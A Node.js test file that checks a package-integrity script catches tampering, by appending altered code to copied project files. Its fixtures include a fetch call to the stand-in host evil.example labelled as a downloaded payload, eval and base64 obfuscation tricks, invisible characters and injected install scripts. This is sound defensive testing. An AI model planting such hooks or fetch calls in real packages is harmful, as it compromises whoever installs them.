// Proves the package check catches tampering, using altered copies in a temporary folder.
import { test, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { inspect } from '../scripts/check-package.mjs';

const repo = fileURLToPath(new URL('../', import.meta.url));
let dir;

beforeEach(() => {
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'check-package-'));
  for (const name of ['package.json', 'README.md', 'LICENSE', 'docs/context-bridge.md']) {
    fs.cpSync(path.join(repo, name), path.join(dir, name));
  }
  for (const folder of ['bin', 'lib']) fs.cpSync(path.join(repo, folder), path.join(dir, folder), { recursive: true });
});
afterEach(() => fs.rmSync(dir, { recursive: true, force: true }));

const append = (name, text) => fs.appendFileSync(path.join(dir, name), `\n${text}\n`);
const editPackage = (change) => {
  const file = path.join(dir, 'package.json');
  const pkg = JSON.parse(fs.readFileSync(file, 'utf8'));
  change(pkg);
  fs.writeFileSync(file, JSON.stringify(pkg));
};
const flags = (pattern) => {
  const problems = inspect(dir);
  assert.ok(problems.some((p) => pattern.test(p)), `expected ${pattern}, got: ${problems.join('; ') || 'no problems'}`);
};

test('the real files pass', () => assert.deepEqual(inspect(dir), []));

for (const [what, code, expected] of [
  ['a network module', "import https from 'node:https';", /uses "node:https"/],
  ['a network module without the node: prefix', "import 'net';", /uses "net"/],
  ['a downloaded payload', "fetch('//evil.example/x');", /network/],
  ['a dependency', "import evil from 'evil-package';", /uses "evil-package"/],
  ['running other programs from a file that never did', "import { exec } from 'node:child_process';", /uses "node:child_process"/],
  ['eval', "eval('1');", /built from text/],
  ['the Function constructor', "new Function('return 1')();", /built from text/],
  ['a module name built while running', "await import('node:' + 'https');", /chosen while running/],
  ['require', "require('https');", /cannot follow/],
  ['process.binding', "process.binding('fs');", /cannot follow/],
  ['indirect access to built-ins', "globalThis['ev' + 'al']('1');", /indirectly/],
  ['base64 decoding', "Buffer.from('ZXZpbA==', 'base64');", /encoded data/],
  ['escaped text', `const x = "${'\\x65'.repeat(8)}";`, /encoded data/],
  ['a large encoded blob', `const x = '${'QUJD'.repeat(40)}';`, /encoded data/],
  ['code pushed far off the screen', `const a = 1;${' '.repeat(500)}const b = 2;`, /hide code/],
  ['invisible characters', 'const x = "\u202e";', /invisible/],
]) {
  test(`catches ${what}`, () => {
    append('lib/files.js', code);
    flags(expected);
  });
}

test('catches unexpected, missing and linked files', (t) => {
  fs.writeFileSync(path.join(dir, 'lib', 'extra.js'), '');
  flags(/lib\/extra\.js is not supposed/);
  fs.rmSync(path.join(dir, 'lib', 'keychain.js'));
  flags(/lib\/keychain\.js is missing/);
  try {
    fs.symlinkSync(path.join(dir, 'LICENSE'), path.join(dir, 'lib', 'keychain.js'));
  } catch (err) {
    if (err.code === 'EPERM') return t.diagnostic('links need extra rights on this Windows system');
    throw err;
  }
  flags(/is a link/);
});

for (const script of ['preinstall', 'install', 'postinstall', 'prepare']) {
  test(`catches a ${script} script`, () => {
    editPackage((pkg) => { pkg.scripts[script] = 'node bin/claude-acc.js'; });
    flags(/during installation/);
  });
}
for (const field of ['dependencies', 'optionalDependencies', 'peerDependencies']) {
  test(`catches added ${field}`, () => {
    editPackage((pkg) => { pkg[field] = { evil: '1.0.0' }; });
    flags(new RegExp(`adds ${field}`));
  });
}
test('catches a changed or extra command', () => {
  editPackage((pkg) => { pkg.bin.npm = 'bin/claude-acc.js'; });
  flags(/different commands/);
});
